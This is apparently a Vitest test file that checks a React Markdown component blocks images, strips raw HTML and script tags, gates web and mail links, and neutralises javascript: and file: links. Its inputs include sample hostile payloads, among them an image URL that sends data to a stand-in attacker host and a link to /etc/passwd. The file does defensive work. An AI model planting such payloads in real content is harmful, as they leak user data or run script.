// @vitest-environment happy-dom
import { render } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'

import { Markdown } from './markdown'

vi.mock('#i18n', () => ({ i18n: { t: (key: string) => key } }))

function html(markdown: string): string {
  return render(<Markdown mode="static">{markdown}</Markdown>).container.innerHTML
}

describe('Markdown', () => {
  it('blocks images, which would load any address, and keeps their text', () => {
    const output = html('![my cv](https://attacker.test/collect?data=secret)')
    expect(output).not.toContain('<img')
    expect(output).not.toContain('attacker.test')
    expect(output).toContain('my cv')
  })

  it('drops raw HTML', () => {
    const output = html('Hello <img src="https://attacker.test/x"> <script>alert(1)</script>')
    expect(output).not.toContain('<img')
    expect(output).not.toContain('<script')
  })

  it('makes web and mail links ask before opening', () => {
    for (const link of ['[posting](https://jobs.example/1)', '[me](mailto:me@example.com)']) {
      const output = html(link)
      expect(output).toContain('data-streamdown="link"')
      expect(output).not.toContain('href=')
    }
  })

  it('keeps only the text of other links', () => {
    for (const link of ['[click](javascript:alert(1))', '[click](file:///etc/passwd)']) {
      const output = html(link)
      expect(output).not.toContain('data-streamdown="link"')
      expect(output).not.toMatch(/javascript:|file:/)
      expect(output).toContain('click')
    }
  })
})
